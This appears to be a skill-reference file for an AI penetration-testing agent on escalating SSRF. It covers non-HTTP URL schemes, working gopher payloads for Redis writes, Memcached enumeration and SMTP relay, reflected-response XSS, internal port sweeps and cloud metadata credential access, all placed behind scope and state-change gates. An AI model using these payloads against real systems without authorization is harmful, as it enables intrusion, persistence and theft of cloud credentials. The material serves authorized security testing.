# SSRF — URL Schemes & Escalation

## URL scheme exploitation

Once any URL-fetching primitive is confirmed, non-`http(s)` schemes reach further than a browser normally would:
```
file://    local file read
dict://    dict://internal-host:11211/stat  — banner-grab/interact with a raw TCP service via the dict protocol's line format
sftp://    trigger an outbound SFTP connection (auth-failure timing can still confirm host/port reachability)
tftp://    trigger a UDP TFTP request — useful where only UDP egress is available
ldap://    query an internal LDAP directory (pairs with web-injection-other's LDAP Injection once reached)
gopher://  craft a raw byte stream inside the URL to smuggle a request into another protocol (Redis/Memcached/SMTP chains) — turns SSRF into a raw-socket primitive
```

### gopher payload construction

The gopher scheme takes `gopher://<host>:<port>/_<URL-encoded byte stream>`. Use an installed generator for the target protocol, not a hand-written replacement when one is missing (`rules/core.md` §5). Exegol FULL includes Gopherus at `/opt/tools/Gopherus/gopherus.py`, run with `/opt/tools/Gopherus/venv/bin/python2 /opt/tools/Gopherus/gopherus.py`; `gopherus.py` is only an interactive-shell alias. Check those paths before use; if unavailable or the required protocol is unsupported, hand back the exact missing generator/capability. The shapes below explain generated wire payloads, not authorization to build replacements:

```
# Redis SET (key-value write — e.g. plant a scheduled persistence or config item):
gopher://127.0.0.1:6379/_%0d%0a*3%0d%0a$3%0d%0aSET%0d%0a$3%0d%0akey%0d%0a$5%0d%0avalue%0d%0a*1%0d%0a$4%0d%0aQUIT%0d%0a
# (the RESP wire format: *<argc> CRLF, then $<len> CRLF <arg> CRLF per arg, all %-encoded)

# Memcached STATS (banner/enum — plain text protocol, no framing):
gopher://127.0.0.1:11211/_%0d%0astats%0d%0aquit%0d%0a

# SMTP MAIL (relay probe — EHLO then MAIL FROM / RCPT TO):
gopher://127.0.0.1:25/_%0d%0aEHLO%20canary%0d%0aMAIL%20FROM%3A%3Ctest%40canary%3E%0d%0aRCPT%20TO%3A%3Cvictim%40internal%3E%0d%0aQUIT%0d%0a
```

Key mechanics: `%0d%0a` terminates each protocol line (Redis/Memcached/SMTP); a trailing `QUIT`/final command closes the session cleanly. FastCGI needs the binary `FCGI_BEGIN_REQUEST` record: use Gopherus's fastcgi template.

**Impact discipline**: gopher-to-Redis/Memcached write primitives are server-state changes (`state-change` gate per `rules/core.md` §2) — a read-only probe (STATS, INFO, EHLO/NOOP) confirms the sink without writing anything; gate before the first write payload.

## Upgrade to XSS

Where the SSRF'd response is reflected into the page, a `Content-Type: text/html` response from the attacker-controlled target can execute as XSS in the victim's session: a second finding.

## High-value internal targets

**A back end not yet known**: walk the internal range the application names or its errors show (`http://192.168.0.<1-254>:8080/`), then other web ports on what answers, and read status and length. It is a sweep: a `noise` gate with range, ports and rate, inside the scope.

Cloud metadata endpoints (`169.254.169.254` and the provider variants) and loopback-only services are the usual first targets, plus admin panels found in `web-recon`. Confirm a metadata endpoint with `references/metadata-endpoints.md`; when a credential/token body comes back, stop and route to the provider skill: `skill_ref('cloud-aws-methodology', 'compute-ec2-access')`, `skill_ref('cloud-azure-methodology', 'compute-vms')`, `skill_ref('cloud-gcp-methodology', 'compute-engine')` (`cloud-methodology` for provider-neutral triage).
